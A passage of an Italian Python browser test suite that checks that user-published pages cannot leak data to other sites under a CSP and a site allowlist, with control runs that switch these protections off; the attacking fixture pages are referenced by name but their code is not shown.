    ladra = pubblicate.pubblica("max", "Ladra", LADRA)["url"]
    normale = pubblicate.pubblica("max", "Normale", NORMALE)["id"]
    qui = f"http://127.0.0.1:{porta}"
    async with pilota.Browser() as b:
        async def insieme(pagina: str):
            """Le stesse prove, in un'altra scheda, per la pagina che ha la memoria."""
            s = await b.scheda()
            await s.manda("Page.addScriptToEvaluateOnNewDocument", source=ASCOLTA)
            await s.apri(qui + pubblicate.pubblica("max", "Con la memoria", con_memoria(pagina))["url"])
            return s
        s = await b.scheda()
        await s.manda("Page.addScriptToEvaluateOnNewDocument", source='addEventListener("message", (e) => { if (e.data === "finita") window.__finita = true; });')
        await s.apri(qui + ladra)
        m = await insieme(LADRA)
        arrivata = await s.finche("window.__finita", 30) and await m.finche("window.__finita", 30)  # le ha provate tutte, e adesso scappa verso l'altro sito
        await asyncio.sleep(1.5)
        ver(arrivata and "Fatta con Jack" in await s.valuta("document.documentElement.outerHTML") and not bussate,
            "da una pagina online non esce niente verso un altro sito", (arrivata, bussate))
        nuovo = int(await s.valuta("(navigator.userAgent.match(/Chrome\\/(\\d+)/) || [0, 0])[1]")) >= pubblicate._CHIUDE_DAL
        regole, pubblicate.CSP = pubblicate.CSP, ""
        if nuovo:
            await s.apri(qui + ladra)
            ver(await s.finche("window.__finita", 30) and not bussate, "l'elenco dei siti basterebbe anche da solo", bussate)
        dal, pubblicate._CHIUDE_DAL = pubblicate._CHIUDE_DAL, 9999  # la controprova: senza le regole ne' l'elenco uscirebbe eccome
        await s.apri(qui + ladra)
        diverse = lambda: {x.split("?")[0] for x in bussate}  # noqa: E731
        await aspetta(lambda: len(diverse()) >= 5)
        pubblicate.CSP, pubblicate._CHIUDE_DAL = regole, dal
        ver(len(diverse()) >= 5, "controprova: senza le regole uscirebbe", diverse())
        furba = pubblicate.pubblica("max", "Furba", FURBA)["url"]
        if nuovo:
            await s.apri(qui + furba)
            m = await insieme(FURBA)
            arrivata = await s.finche("window.__finita", 30) and await m.finche("window.__finita", 30)
            await asyncio.sleep(2)
            ver(arrivata and not porte.passati, "nemmeno dalle strade che la CSP non vede, e dalle cornici che si crea da sola", (arrivata, porte.passati))
        dal, pubblicate._CHIUDE_DAL = pubblicate._CHIUDE_DAL, 9999  # la controprova: senza l'elenco dei siti uscirebbe
        for _ in range(3):  # una volta ogni tanto il browser un tentativo non lo fa proprio: riaprendo la pagina si'
            await s.apri(qui + furba)
            await aspetta(lambda: len(porte.passati) >= 3, 5)
            if len(porte.passati) >= 3:
                break
        pubblicate._CHIUDE_DAL = dal
        ver(len(porte.passati) >= 3 and "filo" not in porte.passati, "controprova: senza l'elenco uscirebbe, ma il filo diretto dalla pagina no", porte.passati)
        for pagina in (TOCCHI, con_memoria(TOCCHI)):
            await tocchi(b, qui, nuovo, pubblicate.pubblica("max", "Tocchi", pagina)["url"])
        await s.apri(f"{qui}/prova-cornice/{normale}")
        await s.finche("esito.textContent.includes('modulo_js')", 60)
        e = await s.valuta("JSON.parse(esito.textContent)")
        funziona = {"stile": "rgb(1, 2, 3)", "eval": 42, "immagine": 7, "operaio": 42, "modulo": "4", "tela": True, "modulo_js": 9}
        ver(e == funziona, "un'app normale funziona come prima", e)
        m = await insieme(NORMALE)
        await m.finche("window.__esito", 60)
        ver(await m.valuta("window.__esito") == funziona, "e lo stesso una con la memoria", await m.valuta("window.__esito"))
        await memoria(b, qui)
        await provate_in_code(b, qui)


if pilota.si_puo():
    asyncio.run(col_browser())
else:
    print("(qui un browser non parte: la parte col browser vero e' saltata)")

print(f"{'TUTTO OK' if not ko else 'QUALCOSA NON VA'}: {fatti - ko} su {fatti}")
sys.stdout.flush()
os._exit(1 if ko else 0)
